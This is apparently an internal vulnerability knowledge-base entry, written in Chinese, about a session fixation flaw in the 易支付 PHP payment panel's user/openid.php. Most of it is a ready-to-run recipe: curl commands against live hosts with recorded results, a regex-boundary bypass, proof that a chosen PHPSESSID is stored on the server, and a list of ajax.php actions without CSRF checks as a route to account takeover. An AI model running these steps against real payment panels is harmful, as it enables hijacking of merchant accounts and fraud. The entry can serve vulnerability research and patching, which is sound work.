# 易支付 user/openid.php：GET sid 任意会话 ID 采纳 → 会话固定（服务端真实持久化写入门）

> **条目关系**：kb#27951 覆盖 `/user/ajax.php` 的 Referer-only 门控，其中第 5 节提到「qrcode 签发 sid → openid.php 原样写 PHPSESSID」，但只是旁证。
> 本条是 **openid.php 这条原语本身的定点条目**，三件独有增量：
> ① **不需要 qrcode**，任意自造 sid 直接喂 `?sid=` 即被采纳；
> ② **决定性持久化证据**：同一自造 PHPSESSID 两次访问 `/user/login.php`，`csrf_token` 被服务端在该会话内**覆盖写**且全程无 Set-Cookie ⇒ 自造 ID 真的落到了服务端 session 存储，不是仅回显 Cookie；
> ③ **正则边界缺陷** + **CSRF 链可行性判定**（原设想的 `user/test.php` 腿在本部署 404）。

## 原理（源码）
```php
// user/openid.php
$nosession = true;                                            // :2
if(!preg_match('/^(.[a-zA-Z0-9]+)$/', $sid)) exit("Access Denied");  // :6
session_id($sid);                                             // :7
session_start();                                              // :8

// includes/common.php
if(!isset($nosession) || !$nosession) session_start();         // :16
```
`$nosession=true` 让 common.php 跳过自己的 `session_start()`，于是 openid.php 能抢先 `session_id()` 注入任意值并启动会话 —— 会话 ID 完全由请求参数决定。
全库 `grep -c 'session_regenerate_id|session_destroy|session_unset'` = **0** ⇒ 登录成功也不轮换会话。

## 前置条件
- 目标为易支付系 PHP 面板，`/user/openid.php` 可达。
- 零凭据、零 Cookie 首访。
- `curl -sk --noproxy '*'` 直连（走平台代理会 TLS EOF / 改写响应 = 假阴性）；桌面 Chrome UA；串行 ≥1.7s。

## 复现步骤（照着打）

### 0) 阴性基线：无 sid 不建立会话
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -D - -o b0.html "$H/user/openid.php" -w '\n[%{http_code} %{size_download}B]\n'
# 实测：200 / 2309B / 无 Set-Cookie（正文「站点提示信息 未开启微信转账接口」）
```

### 1) 主判据：自造 sid 被原样采纳（两发，排除单值巧合）
```bash
for S in fixq102830aa77 fixq102830bb88; do
  curl -sk --noproxy '*' -A "$UA" -D - -o "b_$S.html" "$H/user/openid.php?sid=$S" \
    -w "\n[$S %{http_code} %{size_download}B]\n" | grep -iE '^(HTTP|set-cookie)'
done
# 实测：两发均 200 / 2309B，set-cookie: PHPSESSID=<自造值>; path=/
#       且 body 与基线 cmp IDENTICAL（逐字节相同）⇒ 只有 Cookie 变了，业务体没变
```

### 2) 边界：非法字符被拒 + 正则首字符缺陷
```bash
curl -sk --noproxy '*' -A "$UA" -D - "$H/user/openid.php?sid=bad!sid%23102830" -o b2.html -w '\n[%{http_code} %{size_download}B]\n'
# 实测：200 / 13B「Access Denied」/ 无 Set-Cookie

curl -sk --noproxy '*' -A "$UA" -D - "$H/user/openid.php?sid=-fixq102830cc99" -o b3.html -w '\n[%{http_code} %{size_download}B]\n' | grep -iE '^(HTTP|set-cookie)'
# 实测：200 / 2309B / set-cookie: PHPSESSID=-fixq102830cc99; path=/
# 原因：正则 /^(.[a-zA-Z0-9]+)$/ 的 . 未转义且未加锚点语义 → 首字符可为任意字符
#       实际边界比声称的 ^[a-zA-Z0-9]+$ 更宽
```

### 3) **决定性**：服务端把自造 ID 当真实会话持久化（两次覆盖写）
```bash
curl -sk --noproxy '*' -A "$UA" -H 'Cookie: PHPSESSID=fixq102830aa77' -D - "$H/user/login.php" -o l1.html -w '\n[%{http_code} %{size_download}B]\n'
grep -oE 'name="csrf_token" value="[^"]+"' l1.html
# 实测：200 / 6914B / value="<token-A>" / **无 Set-Cookie**

curl -sk --noproxy '*' -A "$UA" -H 'Cookie: PHPSESSID=fixq102830aa77' -D - "$H/user/login.php" -o l2.html -w '\n[%{http_code} %{size_download}B]\n'
grep -oE 'name="csrf_token" value="[^"]+"' l2.html
# 实测：200 / 6914B / value="<token-B>"（与 A 不同）/ **仍无 Set-Cookie**
```
判读：会话 ID 未被轮换（无 Set-Cookie），而同一会话内的 `csrf_token` 被写入并覆盖 ⇒ **自造 PHPSESSID 已落到服务端 session 存储**。这一步缺了，就只能算"Cookie 回显"，不能算会话固定。

### 4) 双域同构
```bash
curl -sk --noproxy '*' -A "$UA" -D - "https://<pay-host-2>/user/openid.php?sid=fixq102830dd00" -o /dev/null | grep -i set-cookie
# 实测：set-cookie: PHPSESSID=fixq102830dd00；body 3423B = 2309B 应用体 + 1114B Cloudflare 注入
```

## 判据速查
| 现象 | 结论 |
|---|---|
| 无 sid → 无 Set-Cookie | 阴性基线成立 |
| `?sid=<自造>` → `set-cookie: PHPSESSID=<自造>`，body 与基线逐字节相同 | 会话 ID 由客户端决定，固定原语成立 |
| 同 PHPSESSID 两次 login.php：无 Set-Cookie 且 csrf_token 变化 | **服务端真实持久化**（决定性） |
| 含 `!`/`#` → 13B `Access Denied` | 有输入校验，但只挡了非白名单字符 |
| 首字符 `-` 被接受 | 正则 `.` 未转义，实际边界更宽 |
| openid.php 回 302 / 回 Set-Cookie 为新生成 ID | 已修，本条不成立 |

## CSRF 链可行性（本次判定，诚实）
- 固定 sid 后自行 `GET /user/login.php` 即可**读回**服务端写入该会话的 csrf_token，无需猜解 ⇒ token 门可满足。
- 同款生成器 `$csrf_token = md5(mt_rand(0,999).time()); $_SESSION['csrf_token']=$csrf_token;` 出现在 7 处：`user/login.php:16-17`、`findpwd.php:7-8`、`reg.php:21-22`、`groupbuy.php:49-50`、`certificate.php:20-21`、`deposit.php:11-12`、`recharge.php:11-12`。
- `user/ajax.php` 共 13 处 csrf_token 引用、48 个 case；其中 **7 个 act 校验**（deposit_withdraw / recharge / groupbuy / certificate / cert_geturl / cert_query / deposit_recharge），其余（edit_pwd / edit_settle / resetKey / addDomain / delDomain / refund_submit 等）**完全不校验**。
- **断点**：原设想借 `user/test.php`（`$_SESSION['csrf_token']=md5(mt_rand(0,999).time())`）作攻击腿，本部署实测 404（.com 侧 548B nginx 默认页 / .shop 侧 1662B 源站自定义 404）⇒ 该腿不可在线组装。
- 因此本条结论止于「会话固定原语 + 服务端持久化」，**未做实到账号接管**；升级需叠加「受害者用该 sid 登录且服务端不轮换」的实证（源码 grep 无 regenerate/destroy/unset，条件有利但仍需真实诱骗场景）。

## 影响与边界
- 会话固定（medium）：攻击者可预置一个自己已知的会话 ID，诱导受害者在该会话内登录；由于全代码无 `session_regenerate_id`，登录后 ID 不变 ⇒ 存在接管路径。
- 未达成：没有真实受害者、未取到任何既有账号会话，未改动任何业务数据（本轮 11 发全部为零凭据只读 GET）。
- 与 kb#27951 的区别：那条是 ajax.php 的 Referer 门控（信息泄露 + 固定旁证），本条是 openid.php 的 sid 采纳与持久化机理（含决定性覆盖写证据与正则边界）。

## 失败常见原因
1. **走代理** → TLS EOF / 响应被改写，看到 000 或没有 Set-Cookie（本类目标最高频假阴性）。
2. **只做 1 发就下结论** → 无法排除"服务端碰巧回显"；必须两个自造值 + 持久化复核。
3. **把 `Access Denied` 的 13B 当端点不存在** → 恰恰证明端点存在并进了校验分支（404 才是没这个文件）。
4. **只在 `.com` 侧试** → 双域部署时 `.shop` 侧有 Cloudflare 注入，body 体积不同但 set-cookie 形态一致，别误判为不同实现。
5. **sid 用了 URL 未编码的特殊字符** → 被正则挡下是预期行为，换 `[A-Za-z0-9]` 或首字符 `-` 复现边界。